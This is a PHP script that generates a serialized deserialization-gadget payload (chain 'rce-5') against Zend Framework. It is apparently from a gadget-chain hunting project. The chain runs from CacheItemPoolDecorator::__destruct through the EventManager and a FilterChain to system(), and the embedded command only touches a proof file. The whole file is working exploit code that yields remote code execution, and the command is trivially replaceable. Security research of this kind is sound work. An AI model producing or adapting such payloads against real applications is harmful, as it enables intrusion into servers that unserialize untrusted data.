<?php
/**
 * PHP deserialization-chain payload generator
 * project: zendframework  chain: rce-5
 * chain: Zend\Cache\Psr\CacheItemPool\CacheItemPoolDecorator::__destruct → CacheItemPoolDecorator::__destruct -> commit -> save -> storage(Memory)::setItem -> EventManager::triggerPre -> triggerListeners -> call_user_func(CallbackHandler(FilterChain)) → exh/tests/rce-5.sh
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_rce-5.php > payload.ser
 */

namespace Zend\Cache\Psr\CacheItemPool {
#[\AllowDynamicProperties]
class CacheItemPoolDecorator {
    public $storage;
    public $deferred;
}

#[\AllowDynamicProperties]
class CacheItem {
    public $key;
    public $value;
    public $isHit;
    public $expiration;
    public $ttl;
    public $tz;
}
}

namespace Zend\Cache\Storage\Adapter {
#[\AllowDynamicProperties]
class Memory {
    public $data;
    public $events;
    public $eventHandles;
    public $pluginRegistry;
    public $capabilities;
    public $capabilityMarker;
    public $options;
}

#[\AllowDynamicProperties]
class MemoryOptions {
    public $memoryLimit;
    public $__prioritizedProperties__;
    public $adapter;
    public $keyPattern;
    public $namespace;
    public $readable;
    public $ttl;
    public $writable;
    public $__strictMode__;
}
}

namespace Zend\EventManager {
#[\AllowDynamicProperties]
class EventManager {
    public $events;
    public $eventClass;
    public $identifiers;
    public $sharedManager;
}
}

namespace Zend\Stdlib {
class PriorityQueue implements \Serializable {
    // Serializable stub: serialize() returns embedded data
    public function serialize(): string { return "a:1:{i:0;a:2:{s:4:\"data\";O:27:\"Zend\\Stdlib\\CallbackHandler\":2:{s:11:\"\x00*\x00callback\";a:2:{i:0;O:23:\"Zend\\Filter\\FilterChain\":1:{s:10:\"\x00*\x00filters\";C:25:\"Zend\\Stdlib\\PriorityQueue\":250:{a:2:{i:0;a:2:{s:4:\"data\";a:2:{i:0;O:14:\"Zend\\Json\\Expr\":1:{s:13:\"\x00*\x00expression\";s:64:\"touch '/data/phpggc-hunt/projects/zendframework/exh/proof/rce-5'\";}i:1;s:10:\"__toString\";}s:8:\"priority\";i:3;}i:1;a:2:{s:4:\"data\";s:6:\"system\";s:8:\"priority\";i:2;}}}}i:1;s:6:\"filter\";}s:11:\"\x00*\x00metadata\";a:2:{s:5:\"event\";s:11:\"setItem.pre\";s:8:\"priority\";i:1;}}s:8:\"priority\";i:1;}}"; }
    public function unserialize($data): void {}
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Zend\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00Zend\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00storage", "\x00Zend\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00deferred"];
$v2 = (new \ReflectionClass('Zend\\Cache\\Storage\\Adapter\\Memory'))->newInstanceWithoutConstructor();
$v2->__props = ["\x00*\x00data", "\x00*\x00events", "\x00*\x00eventHandles", "\x00*\x00pluginRegistry", "\x00*\x00capabilities", "\x00*\x00capabilityMarker", "\x00*\x00options"];
setp($v2, "data", []);
$v4 = (new \ReflectionClass('Zend\\EventManager\\EventManager'))->newInstanceWithoutConstructor();
$v4->__props = ["\x00*\x00events", "\x00*\x00eventClass", "\x00*\x00identifiers", "\x00*\x00sharedManager"];
$v6 = new \Zend\Stdlib\PriorityQueue(); // Serializable stub, data embedded in class definition
setp($v4, "events", ["setItem.pre" => $v6]);
setp($v4, "eventClass", "Zend\\EventManager\\Event");
setp($v4, "identifiers", []);
setp($v4, "sharedManager", false);
setp($v2, "events", $v4);
setp($v2, "eventHandles", []);
setp($v2, "pluginRegistry", null);
setp($v2, "capabilities", null);
setp($v2, "capabilityMarker", null);
$v14 = (new \ReflectionClass('Zend\\Cache\\Storage\\Adapter\\MemoryOptions'))->newInstanceWithoutConstructor();
$v14->__props = ["\x00*\x00memoryLimit", "\x00*\x00__prioritizedProperties__", "\x00*\x00adapter", "\x00*\x00keyPattern", "\x00*\x00namespace", "\x00*\x00readable", "\x00*\x00ttl", "\x00*\x00writable", "\x00*\x00__strictMode__"];
setp($v14, "memoryLimit", null);
setp($v14, "__prioritizedProperties__", []);
setp($v14, "adapter", null);
setp($v14, "keyPattern", "");
setp($v14, "namespace", "zfcache");
setp($v14, "readable", true);
setp($v14, "ttl", 0);
setp($v14, "writable", true);
setp($v14, "__strictMode__", true);
setp($v2, "options", $v14);
setp($v1, "storage", $v2);
$v25 = (new \ReflectionClass('Zend\\Cache\\Psr\\CacheItemPool\\CacheItem'))->newInstanceWithoutConstructor();
$v25->__props = ["\x00Zend\\Cache\\Psr\\CacheItemPool\\CacheItem\x00key", "\x00Zend\\Cache\\Psr\\CacheItemPool\\CacheItem\x00value", "\x00Zend\\Cache\\Psr\\CacheItemPool\\CacheItem\x00isHit", "\x00Zend\\Cache\\Psr\\CacheItemPool\\CacheItem\x00expiration", "\x00Zend\\Cache\\Psr\\CacheItemPool\\CacheItem\x00ttl", "\x00Zend\\Cache\\Psr\\CacheItemPool\\CacheItem\x00tz"];
setp($v25, "key", "rce");
setp($v25, "value", "x");
setp($v25, "isHit", true);
setp($v25, "expiration", null);
setp($v25, "ttl", null);
setp($v25, "tz", null);
setp($v1, "deferred", ["rce" => $v25]);

echo hunt_ws($v1);
}
